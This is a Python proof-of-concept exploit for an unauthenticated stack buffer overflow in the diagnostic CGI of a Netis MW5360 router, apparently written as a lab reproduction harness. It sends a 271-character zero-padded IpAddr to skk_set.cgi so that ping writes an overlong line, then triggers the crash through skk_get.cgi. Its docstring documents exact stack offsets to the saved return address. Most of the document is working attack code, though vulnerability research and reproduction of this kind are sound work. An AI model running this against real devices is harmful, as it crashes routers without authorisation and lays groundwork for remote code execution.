#!/usr/bin/env python3
"""VULN-mw5360-37 — Netis Systems MW5360 V1.0.1.7563 unauthenticated stack buffer
overflow in get_tools_results() (CWE-121) when /tmp/result contains a long line.

Reachability (all unauthenticated):
  GET  /cgi-bin/skk_get.cgi?app=diagnostic  -> skk_get (0x413720) -> loop_get
       (0x413400) over the "all"/diagnostic getter table; entry "result" has
       fn = get_tools_results (0x40cb10).
  POST /cgi-bin/skk_set.cgi  tools_set=1&type=1&IpAddr=<host>  -> setTools
       (0x41458c) runs  system("ping -c 4 -s 56 <host> -W 1000 > /tmp/result &")
       and the first line of /tmp/result is
           PING <host-as-typed> (<resolved ip>): 56 data bytes
       so a numeric host written with many leading zeros (e.g. 264 x '0' +
       "1.0.0.1", which inet_aton parses as 1.0.0.1) is echoed back verbatim.

get_tools_results (0x40cb10) stack frame (sp == fp):
    fp+0x1c   line buffer  0x100   <- fgets(buf, 0x1000, f)  (0x40cc70/0x40cc7c)
    fp+0x11c  accumulator  0x1000  <- sprintf(acc+strlen(acc), "%s;", tmp)
    fp+0x111c temp buffer  0x100   <- memcpy(tmp, buf, strlen(buf)-1)
    fp+0x1220 saved $fp
    fp+0x1224 saved $ra
  For every line:  n = strlen(buf)-1 ; memcpy(fp+0x111c, buf, n)
  The saved $ra is at fp+0x111c + 0x108 (264).  A line of length L>=269 makes
  the memcpy write over the saved $fp/$ra with line bytes -> SIGSEGV on return.
  (Separately fgets(0x1000) into a 0x100 buffer can also smash the accumulator.)

The trigger line produced by ping is 30 + len(host) bytes ("PING " + host +
" (1.0.0.1): 56 data bytes"), so host length 271 gives a 301-byte line.

Side note: the same POST also trips the setTools 0x80-byte sprintf overflow
(reported separately as VULN-mw5360-30).  That only kills the skk_set child
*after* system() already launched ping, and skk_set.cgi answers ["LOCK"] from
then on; skk_get.cgi still runs.  The crash proven here is the one recorded in
boa.log as ./skk_get.cgi(segv_handler+0x40)[0x4071d0].

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get routerState reports login_flag=0;
  3. baseline getter: GET skk_get?app=diagnostic returns result field
     "The Router is ready." and a complete JSON body (no /tmp/result yet);
  4. control: tools_set with IpAddr=127.0.0.1 -> ["SUCCESS"], /tmp/result gets
     a short line, the following skk_get returns a COMPLETE body (ends '}')
     containing "PING 127.0.0.1" and no new segv_handler line;
  5. trigger file: tools_set with IpAddr = 264 x '0' + "1.0.0.1" makes ping
     write a 301-byte first line to /tmp/result;
  6. trigger: the following GET skk_get?app=diagnostic returns a TRUNCATED
     body (does not end with '}', contains '"result":') and boa.log gains
     "./skk_get.cgi(segv_handler+0x40)[0x4071d0]";
  7. boa is still alive (GET /login.html -> 200).

Observation of /var/log/boa.log and /tmp/result uses `docker exec` on the lab
container found through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-37-stkof-gettoolsresults-line.py --target http://127.0.0.1:56467
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-37-stkof-gettoolsresults-line.py --target 127.0.0.1 --port 56467
"""
import argparse
import json
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
SKKSET_GET = "/cgi-bin/skk_get.cgi?app=routerState"
SKKSET_GET_DIAG = "/cgi-bin/skk_get.cgi?app=diagnostic"
SEGV_MARK = "skk_get.cgi(segv_handler"
SEGV_SET_MARK = "skk_set.cgi(segv_handler"
LONG_HOST = "0" * 264 + "1.0.0.1"   # 271 chars; inet_aton -> 1.0.0.1; ping line = 301 bytes


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def result_file(container):
    _, out = dexe(container, "cat /tmp/result 2>/dev/null")
    return out


def wait_result(container, needle, tries=40):
    """Bounded wait: ping runs in the background; wait until /tmp/result is complete."""
    last = ""
    for _ in range(tries):
        last = result_file(container)
        if needle in last:
            return True, last
        time.sleep(0.5)
    return False, last


def tools_post(base, ipaddr, timeout=10):
    params = {"tools_set": "1", "type": "1", "IpAddr": ipaddr}
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{SKKSET_GET}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. baseline getter run (no /tmp/result) ----------------------------
    st, body = http_request(f"{base}{SKKSET_GET_DIAG}")
    ok3 = (st == 200 and '"result":' in body and body.rstrip().endswith("}")
           and "The Router is ready." in body)
    checks.add("baseline: skk_get?app=diagnostic invokes get_tools_results (result='The Router is ready.', complete JSON)",
               ok3, f"HTTP {st} len={len(body)} tail={body[-40:]!r}")

    # --- 4. control: short host ---------------------------------------------
    st, body = tools_post(base, "127.0.0.1")
    ok4a = st == 200 and '"SUCCESS"' in body
    checks.add("control: tools_set=1 & type=1 & IpAddr=127.0.0.1 -> [\"SUCCESS\"]",
               ok4a, f"HTTP {st} body={body[:80]!r}")
    got, res = wait_result(container, "packet loss", tries=30)
    line1 = res.splitlines()[0] if res else ""
    checks.add("control: /tmp/result holds the short ping output (line1 length <= 265)",
               got and len(line1) <= 265, f"got={got} line1_len={len(line1)} line1={line1[:80]!r}")
    st, body = http_request(f"{base}{SKKSET_GET_DIAG}")
    ok4b = (st == 200 and "PING 127.0.0.1" in body and body.rstrip().endswith("}"))
    checks.add("control: skk_get?app=diagnostic reads /tmp/result, returns COMPLETE JSON, no crash",
               ok4b, f"HTTP {st} len={len(body)} ends}}={body.rstrip().endswith('}')}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short /tmp/result adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 5. trigger file: long ping line in /tmp/result ---------------------
    st, body = tools_post(base, LONG_HOST)
    checks.add("trigger: tools_set with 271-char numeric IpAddr kills the skk_set child (empty body; VULN-30 side effect)",
               not (st == 200 and '"SUCCESS"' in body), f"HTTP {st} body={body[:80]!r}")
    got, res = wait_result(container, "packet loss", tries=60)
    line1 = res.splitlines()[0] if res else ""
    checks.add("trigger: /tmp/result first line is > 265 bytes (memcpy length = len-1 >= 268)",
               got and len(line1) >= 269, f"got={got} line1_len={len(line1)} head={line1[:60]!r}")

    # --- 6. trigger: GET skk_get -> get_tools_results overflows ------------
    st, body = http_request(f"{base}{SKKSET_GET_DIAG}")
    ok6a = (st == 200 and '"result":' in body and not body.rstrip().endswith("}"))
    checks.add("trigger: skk_get?app=diagnostic response is TRUNCATED (get_tools_results died mid-print)",
               ok6a, f"HTTP {st} len={len(body)} ends}}={body.rstrip().endswith('}')} tail={body[-60:]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records skk_get.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2, f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 7. boa is still alive ----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI child dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi tools_set=1&type=1&IpAddr=<264 x '0'+1.0.0.1> "
          "made ping write a 301-byte first line into /tmp/result; the following unauthenticated "
          "GET /cgi-bin/skk_get.cgi?app=diagnostic crashed netis.cgi in get_tools_results "
          "(fgets(0x1000) into 0x100 buffer; memcpy(strlen-1) into 0x100 temp at fp+0x111c, "
          "$ra at +264): HTTP 200 TRUNCATED body, boa.log gained "
          "'./skk_get.cgi(segv_handler+0x40)[0x4071d0]'; control IpAddr=127.0.0.1 -> complete "
          f"JSON and no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
